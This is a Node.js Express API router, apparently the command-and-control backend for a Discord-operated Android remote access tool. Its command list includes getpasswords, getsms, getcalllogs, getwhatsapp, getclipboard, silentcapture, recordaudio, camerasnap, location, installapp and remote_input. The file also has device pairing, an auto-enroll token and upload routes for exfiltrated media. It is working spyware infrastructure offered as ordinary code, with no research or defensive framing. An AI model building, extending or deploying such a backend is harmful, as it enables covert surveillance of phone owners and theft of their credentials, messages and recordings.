const express = require('express');
const multer = require('multer');
const path = require('path');
const crypto = require('crypto');
const { z } = require('zod');

// Supported device commands
const DEVICE_COMMANDS = new Set([
  'apps', 'lock', 'say', 'sayurdu', 'playaudio', 'stopaudio', 'pauseaudio', 'resumeaudio',
  'audiostatus', 'parentpin', 'shield', 'screenshot', 'files', 'filestat', 'mkdir',
  'rename', 'move', 'delete', 'uploadfile', 'readtext', 'download', 'volume', 'info',
  'permstatus', 'location', 'camerasnap', 'contactlookup', 'smsdraft', 'fileshareintent',
  'quicklaunch', 'torchpattern', 'ringtoneprofile', 'screentimeoutset', 'mediacontrol',
  'randomquote', 'fakecallui', 'shakealert', 'vibratepattern', 'beep', 'countdownoverlay',
  'flashtext', 'coinflip', 'diceroll', 'randomnumber', 'quicktimer', 'soundfx',
  'prankscreen', 'show', 'message', 'lockapp', 'unlockapp', 'lockedapps', 'usage',
  'wallpaper', 'bluetooth', 'silentcapture', 'scary_mode', 'getsms', 'getcalllogs',
  'getaccounts', 'getclipboard', 'recordaudio', 'installapp', 'gethistory', 'sysinfo_full',
  'getpasswords', 'sayscary', 'sayscaryurdu', 'getwhatsapp', 'sendwhatsapp', 'setpin',
  'prank_mode', 'spoof', 'openlink', 'getimages', 'remote_input'
]);

function createApiRouter({ store, config, botAuth, deviceAuth }) {
  const router = express.Router();

  // Multer for file uploads
  const upload = multer({
    storage: multer.diskStorage({
      destination: (req, file, cb) => cb(null, config.mediaDir),
      filename: (req, file, cb) => {
        const ext = path.extname(file.originalname || '').replace(/[^a-zA-Z0-9.]/g, '');
        cb(null, `${crypto.randomUUID()}${ext || '.bin'}`);
      }
    }),
    limits: { fileSize: config.maxUploadBytes }
  });

  // === AUTH ===
  function requireAdmin(req, res, next) {
    const guildId = req.body.guildId || req.query.guildId;
    const discordUserId = req.body.discordUserId || req.query.discordUserId;
    if (!guildId || !discordUserId) return res.status(400).json({ error: 'MISSING_PARAMS' });
    if (!store.ensureAdmin(guildId, discordUserId)) return res.status(403).json({ error: 'NOT_AUTHORIZED' });
    next();
  }

  // === ROUTES ===

  // GET /api/v1/health
  router.get('/health', (req, res) => {
    res.json({ status: 'ok', ts: Date.now() });
  });

  // GET /api/v1/capabilities
  router.get('/capabilities', (req, res) => {
    res.json({
      version: config.backendVersion,
      commandCount: DEVICE_COMMANDS.size,
      commands: Array.from(DEVICE_COMMANDS).sort()
    });
  });

  // POST /api/v1/pairing/code
  router.post('/pairing/code', (req, res) => {
    const schema = z.object({
      deviceId: z.string().min(3),
      deviceToken: z.string().optional(),
      enrollmentToken: z.string().optional(),
      name: z.string().optional(),
      model: z.string().optional(),
      androidVersion: z.string().optional(),
      appVersion: z.string().optional(),
    });

    const parsed = schema.safeParse(req.body || {});
    if (!parsed.success) return res.status(400).json({ error: 'INVALID_REQUEST' });

    const data = parsed.data;
    try {
      const reg = store.registerDevice(data);
      const pair = store.createPairingCode(data.deviceId);

      let autoEnrolled = false;
      if (data.enrollmentToken && data.enrollmentToken === config.autoEnrollToken) {
        if (config.autoEnrollGuildId) {
          store.bindChannel({
            guildId: config.autoEnrollGuildId,
            channelId: config.autoEnrollChannelId || '0000',
            deviceId: data.deviceId,
            actorUserId: 'auto-enroll'
          });
          autoEnrolled = true;
        }
      }

      res.json({
        deviceId: data.deviceId,
        deviceToken: reg.token,
        pairCode: pair.code,
        expiresAt: pair.expiresAt,
        autoEnrolled
      });
    } catch (err) {
      res.status(400).json({ error: err.message });
    }
  });

  // POST /api/v1/pairing/claim
  router.post('/pairing/claim', botAuth, (req, res) => {
    const schema = z.object({
      code: z.string().min(4),
      guildId: z.string().min(2),
      channelId: z.string().min(2),
      discordUserId: z.string().min(2),
    });

    const parsed = schema.safeParse(req.body || {});
    if (!parsed.success) return res.status(400).json({ error: 'INVALID_REQUEST' });

    try {
      const result = store.claimPairingCode(parsed.data);
      res.json({ success: true, ...result });
    } catch (err) {
      res.status(400).json({ error: err.message });
    }
  });

  // POST /api/v1/commands
  router.post('/commands', botAuth, requireAdmin, (req, res) => {
    const schema = z.object({
      guildId: z.string().min(2),
      channelId: z.string().min(2),
      discordUserId: z.string().min(2),
      commandName: z.string().min(1),
      payload: z.record(z.any()).optional(),
    });

    const parsed = schema.safeParse(req.body || {});
    if (!parsed.success) return res.status(400).json({ error: 'INVALID_REQUEST' });

    const { guildId, channelId, discordUserId, commandName, payload } = parsed.data;
    
    if (!DEVICE_COMMANDS.has(commandName.toLowerCase())) {
      return res.status(400).json({ error: 'UNKNOWN_COMMAND', supported: DEVICE_COMMANDS.size });
    }

    const binding = store.getBoundDevice({ guildId, channelId });
    if (!binding) return res.status(400).json({ error: 'DEVICE_NOT_BOUND' });

    const command = store.createCommand({
      guildId, channelId, discordUserId, deviceId: binding.device_id,
      commandName: commandName.toLowerCase(), payload: payload || {}
    });

    res.status(202).json({ commandId: command.id, status: 'queued' });
  });

  // POST /api/v1/commands/:id/media
  router.post('/commands/:id/media', deviceAuth, upload.single('file'), (req, res) => {
    if (!req.file) return res.status(400).json({ error: 'FILE_REQUIRED' });
    const { id } = req.params;
    if (!store.verifyMediaAccess(id, req.deviceId)) return res.status(403).json({ error: 'NOT_YOUR_COMMAND' });

    const saved = store.saveMedia({
      commandId: id, fileName: req.file.originalname,
      mimeType: req.file.mimetype, filePath: req.file.path, fileSize: req.file.size
    });

    res.json({ mediaId: saved.mediaId });
  });

  // GET /api/v1/media/:id
  router.get('/media/:mediaId', botAuth, (req, res) => {
    const media = store.getMedia(req.params.mediaId);
    if (!media) return res.status(404).json({ error: 'NOT_FOUND' });
    res.type(media.mime_type).sendFile(path.resolve(media.file_path));
  });

  // GET /api/v1/devices
  router.get('/devices', botAuth, (req, res) => {
    const { guildId, discordUserId } = req.query;
    if (!guildId || !discordUserId) return res.status(400).json({ error: 'MISSING_PARAMS' });
    if (!store.ensureAdmin(guildId, discordUserId)) return res.status(403).json({ error: 'NOT_AUTHORIZED' });
    
    const devices = store.listDevices(guildId);
    res.json({ devices });
  });

  // POST /api/v1/admins
  router.post('/admins', botAuth, requireAdmin, (req, res) => {
    const { guildId, targetUserId, actorUserId } = req.body;
    store.addAdmin({ guildId, targetUserId, actorUserId });
    res.json({ success: true });
  });

  // POST /api/v1/channel-bindings
  router.post('/channel-bindings', botAuth, requireAdmin, (req, res) => {
    const { guildId, channelId, deviceId, actorUserId } = req.body;
    if (!guildId || !channelId || !deviceId) return res.status(400).json({ error: 'MISSING_PARAMS' });
    
    try {
      store.bindChannel({ guildId, channelId, deviceId, actorUserId });
      res.json({ success: true });
    } catch (err) {
      res.status(400).json({ error: err.message });
    }
  });

  return router;
}

module.exports = { createApiRouter, DEVICE_COMMANDS };